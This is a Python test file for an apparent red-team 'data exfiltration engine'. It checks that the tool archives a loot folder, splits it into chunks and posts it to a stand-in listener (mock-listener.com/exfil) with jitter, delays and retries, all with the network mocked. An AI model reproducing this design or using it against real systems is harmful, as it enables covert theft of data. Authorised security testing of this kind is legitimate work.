#!/usr/bin/env python3
"""
tests/test_egress.py - Unit tests for Data Exfiltration Engine
Target: Local Execution (Network Requests and Filesystem Mocked)
"""

import pytest
from unittest.mock import MagicMock, patch, mock_open
from pathlib import Path
from typing import Dict, Any
import base64
import json

from red_audit.scanners.egress import EgressScanner

@pytest.fixture
def dummy_loot(tmp_path):
    """Creates a mock loot directory with one file for testing."""
    loot_dir = tmp_path / "test_output" / "loot"
    loot_dir.mkdir(parents=True, exist_ok=True)
    file1 = loot_dir / "secret.txt"
    file1.write_text("This is secret data.")
    return tmp_path / "test_output", loot_dir

@pytest.fixture
def scanner():
    """Provides a standard EgressScanner instance."""
    return EgressScanner(
        target_url="https://mock-listener.com/exfil",
        output_dir=Path("./dummy"),
        chunk_size_kb=10,
        jitter_percent=0.2,
        min_delay=0.1,
        max_delay=0.5
    )


class TestEgressScanner:

    # --- Validation Tests ---

    def test_validate_url(self, scanner):
        """Verify URL validation logic for schemes and netlocs."""
        assert scanner._validate_url("https://valid-url.com") is True
        assert scanner._validate_url("http://valid-url.com") is True
        assert scanner._validate_url("ftp://invalid-scheme.com") is False
        assert scanner._validate_url("not_a_url") is False

    # --- Archive Logic Tests ---

    def test_archive_loot_success(self, dummy_loot, scanner):
        # FIX: Added `scanner` fixture parameter — was referenced in the body
        # but missing from the signature, causing a NameError at runtime.
        """Verify that loot files are correctly compressed into a ZIP."""
        output_dir, _ = dummy_loot
        scanner.output_dir = output_dir

        archive_path = scanner._archive_loot(output_dir)

        assert archive_path is not None
        assert archive_path.exists()
        assert "exfil_staging.zip" in str(archive_path)

    def test_archive_loot_empty(self, dummy_loot, scanner):
        # FIX: Added `scanner` fixture parameter.
        """Verify behavior when loot directory exists but is empty."""
        output_dir, _ = dummy_loot
        import shutil
        if (output_dir / "loot").exists():
            shutil.rmtree(output_dir / "loot")
        (output_dir / "loot").mkdir()

        scanner.output_dir = output_dir
        archive_path = scanner._archive_loot(output_dir)
        assert archive_path is None

    # --- Exfiltration Engine Tests ---

    @patch("red_audit.scanners.egress.requests.post")
    @patch("time.sleep", return_value=None)
    def test_execute_success(self, mock_sleep, mock_post, dummy_loot, scanner):
        # FIX: Added `scanner` fixture parameter.
        # FIX: Patch path changed from src.red_audit... to red_audit...
        """Verify full chunked exfiltration flow and finding generation."""
        output_dir, _ = dummy_loot
        scanner.output_dir = output_dir

        mock_response = MagicMock()
        mock_response.raise_for_status.return_value = None
        mock_post.return_value = mock_response

        payload = {
            "target_url": "https://mock-listener.com/exfil",
            "output_dir": output_dir,
            "chunk_size_kb": 50
        }

        findings = scanner.execute(payload)

        assert len(findings) == 1
        assert "Successful Data Exfiltration" in findings[0]["title"]
        assert mock_post.called

        sent_payload = mock_post.call_args[1]['json']
        assert "data" in sent_payload
        assert isinstance(sent_payload["data"], str)

    @patch("red_audit.scanners.egress.requests.post")
    @patch("time.sleep", return_value=None)
    def test_retry_mechanism(self, mock_sleep, mock_post, scanner, tmp_path):
        # FIX: Added `scanner` fixture parameter.
        # FIX: Removed double patch("builtins.open") — the second context
        # manager silently shadowed the first, so only the outer mock was
        # ever active, making the inner one unreachable dead code.
        # FIX: Patch path changed from src.red_audit... to red_audit...
        """Verify that the scanner retries on failed requests."""
        # Setup: fail twice then succeed on third attempt
        fail_response = MagicMock()
        fail_response.raise_for_status.side_effect = Exception("Connection Timeout")
        success_response = MagicMock()
        success_response.raise_for_status.return_value = None
        mock_post.side_effect = [fail_response, fail_response, success_response]

        # Create a real archive file in tmp_path to exercise the read loop
        dummy_zip = tmp_path / "exfil_staging.zip"
        dummy_zip.write_bytes(b"small chunk of fake zip data")

        with patch.object(scanner, '_archive_loot', return_value=dummy_zip):
            scanner.output_dir = tmp_path
            scanner.execute({"target_url": "https://test.com"})

        # WHY: 2 failures + 1 success = 3 total post() calls.
        assert mock_post.call_count == 3

    def test_invalid_url_failure(self, scanner):
        """Verify that execution returns empty findings for invalid URLs."""
        findings = scanner.execute({"target_url": "not-a-valid-url"})
        assert len(findings) == 0
